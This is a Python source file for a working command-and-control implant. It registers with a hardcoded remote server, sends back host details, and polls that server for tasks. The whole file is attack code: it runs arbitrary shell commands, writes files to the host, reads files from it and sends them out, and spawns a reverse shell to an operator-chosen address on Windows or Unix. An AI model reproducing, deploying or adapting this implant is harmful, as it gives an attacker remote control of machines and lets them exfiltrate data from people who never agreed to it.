import requests
import time
import platform
import socket
import subprocess
import os
import random
import base64
import binascii
import getpass

from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

# Configuration
SERVER_URL = "https://c2-ex8a.onrender.com"
SLEEP_INTERVAL = 5
JITTER = 2
AGENT_ID = None
REQUEST_TIMEOUT = (5, 30)
COMMAND_TIMEOUT = 60
MAX_RESULT_BYTES = 512 * 1024
MAX_UPLOAD_BYTES = 5 * 1024 * 1024
MAX_UPLOAD_B64_BYTES = ((MAX_UPLOAD_BYTES + 2) // 3) * 4
MAX_BEACON_FAILURES = 3

SESSION = None


def get_session():
    global SESSION
    if SESSION is None:
        retry_options = {
            "total": 3,
            "connect": 3,
            "read": 3,
            "backoff_factor": 0.5,
            "status_forcelist": (429, 500, 502, 503, 504),
        }
        try:
            retry = Retry(
                allowed_methods=frozenset({"GET", "POST"}),
                **retry_options,
            )
        except TypeError:
            retry = Retry(
                method_whitelist=frozenset({"GET", "POST"}),
                **retry_options,
            )
        adapter = HTTPAdapter(max_retries=retry)
        SESSION = requests.Session()
        SESSION.mount("https://", adapter)
        SESSION.mount("http://", adapter)
    return SESSION


def get_local_ip():
    """Find a usable local address without requiring DNS resolution."""
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        sock.connect(("8.8.8.8", 80))
        return sock.getsockname()[0]
    except OSError:
        pass
    finally:
        sock.close()

    try:
        addresses = socket.gethostbyname_ex(socket.gethostname())[2]
        if addresses:
            return addresses[0]
    except OSError:
        pass
    return "127.0.0.1"


def get_username():
    try:
        return getpass.getuser()
    except Exception:
        return os.environ.get("USERNAME") or os.environ.get("USER") or "unknown"


def truncate_output(value):
    if len(value.encode("utf-8")) <= MAX_RESULT_BYTES:
        return value
    truncated = value.encode("utf-8")[:MAX_RESULT_BYTES]
    return truncated.decode("utf-8", errors="ignore") + "\n...[output truncated]"

def register():
    """Register the agent with the C2 server."""
    global AGENT_ID
    url = f"{SERVER_URL}/api/register"
    data = {
        "hostname": socket.gethostname(),
        "ip": get_local_ip(),
        "os": f"{platform.system()} {platform.release()}"
    }
    
    try:
        print(f"[*] Attempting to register with {SERVER_URL}...")
        response = get_session().post(url, json=data, timeout=REQUEST_TIMEOUT)
        if response.status_code == 200:
            AGENT_ID = response.json()["id"]
            print(f"[+] Registered successfully. Agent ID: {AGENT_ID}")
            return True
        else:
            print(f"[-] Registration failed: {response.text}")
            return False
    except Exception as e:
        print(f"[-] Error during registration: {e}")
        return False

def execute_task(task):
    """Execute a task received from the server."""
    task_id = task.get("id")
    command = task.get("command", "")
    arguments = task.get("arguments") or ""
    print(f"[*] Executing task {task_id}: {command or 'unknown'}")
    output = ""
    try:
        if command == "shell":
            # Execute shell command
            cmd = arguments
            if not cmd.strip():
                output = "Shell command is required"
            else:
                try:
                    result = subprocess.run(
                        cmd,
                        shell=True,
                        capture_output=True,
                        text=True,
                        timeout=COMMAND_TIMEOUT,
                    )
                    output = result.stdout + result.stderr
                except subprocess.TimeoutExpired:
                    output = f"Command timed out after {COMMAND_TIMEOUT}s"
        elif command == "whoami":
            # Built-in whoami
            output = get_username()
        elif command == "sleep":
            # Change sleep interval (temporary)
            global SLEEP_INTERVAL
            try:
                SLEEP_INTERVAL = max(1, int(arguments))
                output = f"Sleep interval changed to {SLEEP_INTERVAL}s"
            except (TypeError, ValueError):
                output = "Invalid sleep interval"
        elif command == "upload":
            # Server -> Agent (Write file)
            # Args: <path> <base64_content>
            try:
                path, content = arguments.split(" ", 1)
                if len(content) > MAX_UPLOAD_B64_BYTES:
                    output = f"Upload exceeds {MAX_UPLOAD_BYTES}-byte limit"
                else:
                    decoded = base64.b64decode(content, validate=True)
                    if len(decoded) > MAX_UPLOAD_BYTES:
                        output = f"Upload exceeds {MAX_UPLOAD_BYTES}-byte limit"
                    else:
                        with open(path, "wb") as f:
                            f.write(decoded)
                        output = f"File written to {path}"
            except ValueError:
                output = "Upload expects: <path> <base64_content>"
            except (OSError, binascii.Error) as e:
                output = f"Failed to write file: {e}"
        elif command == "download":
            # Agent -> Server (Read file)
            # Args: <path>
            try:
                path = arguments.strip()
                if not os.path.isfile(path):
                    output = "File not found"
                else:
                    with open(path, "rb") as f:
                        content = base64.b64encode(f.read()).decode("ascii")
                    if len(content) > MAX_RESULT_BYTES:
                        output = (
                            f"ERROR: file too large for result channel "
                            f"({len(content)} Base64 bytes; limit {MAX_RESULT_BYTES})"
                        )
                    else:
                        output = content
            except OSError as e:
                output = f"Failed to read file: {e}"
        elif command == "reverse_shell":
            # Args: <ip> <port>
            try:
                ip, port = arguments.split()
                import threading
                def run_shell(ip, port):
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    try:
                        s.connect((ip, int(port)))
                        if platform.system() == "Windows":
                            subprocess.call(["cmd.exe"], stdin=s, stdout=s, stderr=s)
                        else:
                            os.dup2(s.fileno(), 0)
                            os.dup2(s.fileno(), 1)
                            os.dup2(s.fileno(), 2)
                            subprocess.call(["/bin/sh", "-i"])
                    except Exception as e:
                        pass
                    finally:
                        s.close()
                
                t = threading.Thread(target=run_shell, args=(ip, port))
                t.daemon = True
                t.start()
                output = f"Reverse shell spawned to {ip}:{port}"
            except ValueError:
                output = "reverse_shell expects: <ip> <port>"
        else:
            output = f"Unknown command: {command}"
    except Exception as e:
        output = f"Error executing task: {e}"
    
    # Send results
    if task_id is None:
        print("[-] Cannot submit result for malformed task without an id")
        return
    submit_result(task_id, output)

def submit_result(task_id, output):
    """Submit the result of a task to the server."""
    output = truncate_output(output)
    url = f"{SERVER_URL}/api/results"
    data = {
        "task_id": task_id,
        "output": output
    }
    try:
        response = get_session().post(url, json=data, timeout=REQUEST_TIMEOUT)
        if response.ok:
            print(f"[+] Result submitted for task {task_id} ({response.status_code})")
            return True
        print(f"[-] Result submission failed for task {task_id}: {response.status_code}")
        return False
    except Exception as e:
        print(f"[-] Failed to submit result: {e}")
        return False

def beacon():
    """Send a heartbeat to the server and check for tasks."""
    url = f"{SERVER_URL}/api/beacon/{AGENT_ID}"
    try:
        response = get_session().post(url, timeout=REQUEST_TIMEOUT)
        if response.status_code == 200:
            tasks = response.json()
            if tasks:
                print(f"[*] Received {len(tasks)} tasks")
                for task in tasks:
                    execute_task(task)
            return True
        else:
            print(f"[-] Beacon failed: {response.status_code}")
            return False
    except Exception as e:
        print(f"[-] Beacon error: {e}")
        return False


def register_with_backoff():
    backoff = 1
    while AGENT_ID is None:
        if register():
            return True
        print(f"[*] Retrying registration in {backoff}s")
        time.sleep(backoff)
        backoff = min(backoff * 2, 60)
    return True


def main():
    global AGENT_ID
    register_with_backoff()

    print("[*] Starting beacon loop...")
    beacon_failures = 0
    while True:
        if beacon():
            beacon_failures = 0
        else:
            beacon_failures += 1
            if beacon_failures >= MAX_BEACON_FAILURES:
                print("[*] Beacon failures exceeded limit; attempting to re-register")
                AGENT_ID = None
                register_with_backoff()
                beacon_failures = 0
        
        # Sleep with jitter
        sleep_time = SLEEP_INTERVAL + random.uniform(0, JITTER)
        time.sleep(sleep_time)

if __name__ == "__main__":
    main()
